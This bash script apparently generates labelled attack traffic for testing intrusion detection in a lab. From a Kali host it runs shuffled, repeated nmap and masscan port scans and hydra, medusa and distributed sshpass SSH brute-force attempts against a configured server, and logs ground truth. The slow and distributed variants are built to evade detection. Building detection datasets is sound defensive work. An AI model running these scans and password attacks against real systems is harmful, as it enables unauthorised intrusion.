#!/usr/bin/env bash
# scenarios_kali.sh — attack scenarios that start on KALI (port scan, SSH brute force).
# Every scenario is run REPS times, all runs in RANDOM order, with a random pause
# between runs so that two runs never fall into the same detection window.
#
#   sudo REPS=5 ./scenarios_kali.sh            # all scenarios
#   sudo REPS=1 ONLY="PS01 SB01" ./scenarios_kali.sh
#
# Needs: nmap, masscan, hydra, medusa, sshpass  (all on Kali by default except sshpass)
# Run the benign traffic generator on the client at the SAME time.

set -u
cd "$(dirname "$0")"

# ---------- CHANGE to your lab ----------
SERVER=192.168.10.20          # victim server (sshd, web)
SUBNET=192.168.10.0/24        # for the horizontal scan
KALI=192.168.10.66            # Kali's main address
KALI_ALIASES="192.168.10.67 192.168.10.68 192.168.10.69"   # for distributed brute force
SSH_USER=student              # an account that exists on SERVER
REAL_PASS='<LAB_PASSWORD>'          # its real password (used only for the "success" scenario)
REPS=${REPS:-5}
GAP_MIN=${GAP_MIN:-240}       # seconds between runs (>= longest window you evaluate
GAP_MAX=${GAP_MAX:-420}       #  for the fast scenarios; see the guide)
ONLY=${ONLY:-}
export GT_FILE=${GT_FILE:-./ground_truth_kali.csv}
# ----------------------------------------

# Word lists: N wrong passwords; *_hit has the real password at position 40
mk_wordlist() {  # $1=name $2=count
  [ -f "$1" ] || for i in $(seq 1 "$2"); do echo "wrong$(openssl rand -hex 4)"; done > "$1"
}
mk_wordlist wl_15.txt 15; mk_wordlist wl_30.txt 30; mk_wordlist wl_50.txt 50
mk_wordlist wl_100.txt 100; mk_wordlist wl_300.txt 300
[ -f wl_hit.txt ] || { head -39 wl_100.txt; echo "$REAL_PASS"; tail -n +40 wl_100.txt; } > wl_hit.txt

# Distributed, slow guessing from several source addresses (ssh -b = bind address)
distributed_guess() {  # $1 = attempts per source, $2 = seconds between attempts
  for a in $KALI_ALIASES; do
    ( for i in $(seq 1 "$1"); do
        sshpass -p "wrong$RANDOM" ssh -b "$a" -o StrictHostKeyChecking=no \
          -o UserKnownHostsFile=/dev/null -o PreferredAuthentications=password \
          -o PubkeyAuthentication=no -o NumberOfPasswordPrompts=1 -o ConnectTimeout=5 \
          "$SSH_USER@$SERVER" true 2>/dev/null
        sleep "$2"
      done ) &
  done
  wait
}

# id | attack_type | src | dst | variant | command
SCENARIOS=$(cat <<EOF
PS01|portscan|$KALI|$SERVER|syn-T4-top1000|nmap -sS -T4 -n -Pn --top-ports 1000 $SERVER
PS02|portscan|$KALI|$SERVER|connect-T3-top100|nmap -sT -T3 -n -Pn --top-ports 100 $SERVER
PS03|portscan|$KALI|$SERVER|syn-T2-p1-100|nmap -sS -T2 -n -Pn -p 1-100 $SERVER
PS04|portscan|$KALI|$SERVER|syn-delay5s-p1-60|nmap -sS -n -Pn --scan-delay 5s -p 1-60 $SERVER
PS05|portscan|$KALI|$SERVER|syn-delay20s-p1-45|nmap -sS -n -Pn --scan-delay 20s -p 1-45 $SERVER
PS06|portscan|$KALI|$SUBNET|horizontal-p22,80,443|nmap -sS -T4 -n -Pn -p 22,80,443 $SUBNET
PS07|portscan|$KALI|$SERVER|masscan-rate300|masscan -p1-1000 $SERVER --rate 300 --wait 5
PS08|portscan|$KALI|$SERVER|udp-top50|nmap -sU -T4 -n -Pn --top-ports 50 $SERVER
SB01|ssh_bruteforce|$KALI|$SERVER|hydra-t4-100|hydra -l $SSH_USER -P wl_100.txt -t 4 -I ssh://$SERVER
SB02|ssh_bruteforce|$KALI|$SERVER|hydra-t16-300|hydra -l $SSH_USER -P wl_300.txt -t 16 -I ssh://$SERVER
SB03|ssh_bruteforce|$KALI|$SERVER|hydra-c6s-50|hydra -l $SSH_USER -P wl_50.txt -t 1 -c 6 -I ssh://$SERVER
SB04|ssh_bruteforce|$KALI|$SERVER|hydra-c30s-30|hydra -l $SSH_USER -P wl_30.txt -t 1 -c 30 -I ssh://$SERVER
SB05|ssh_bruteforce|$KALI|$SERVER|hydra-c120s-15|hydra -l $SSH_USER -P wl_15.txt -t 1 -c 120 -I ssh://$SERVER
SB06|ssh_bruteforce|$KALI|$SERVER|hydra-t4-success|hydra -l $SSH_USER -P wl_hit.txt -t 4 -f -I ssh://$SERVER
SB07|ssh_bruteforce|$KALI|$SERVER|medusa-t4-100|medusa -h $SERVER -u $SSH_USER -P wl_100.txt -M ssh -t 4
SB08|ssh_bruteforce|${KALI_ALIASES// /;}|$SERVER|distributed-3src-20s|distributed_guess 20 20
EOF
)

# build the run list: every scenario REPS times, shuffled
RUNLIST=$(for r in $(seq 1 "$REPS"); do echo "$SCENARIOS"; done | shuf)
total=$(echo "$RUNLIST" | grep -c .)
n=0
while IFS='|' read -r id type src dst variant cmd; do
  [ -z "$id" ] && continue
  if [ -n "$ONLY" ] && [[ " $ONLY " != *" $id "* ]]; then continue; fi
  n=$((n+1))
  echo "=== [$n/$total] $id ($variant) ==="
  ./gt_run.sh "$id" "$type" "$src" "$dst" "$variant" -- bash -c "$(declare -f distributed_guess); KALI_ALIASES='$KALI_ALIASES' SSH_USER='$SSH_USER' SERVER='$SERVER' $cmd" \
    < /dev/null > "logs_${id}_$n.txt" 2>&1
  gap=$(( GAP_MIN + RANDOM % (GAP_MAX - GAP_MIN + 1) ))
  echo "    done, sleeping ${gap}s"
  sleep "$gap"
done <<< "$RUNLIST"

echo "Finished. Ground truth: $GT_FILE"
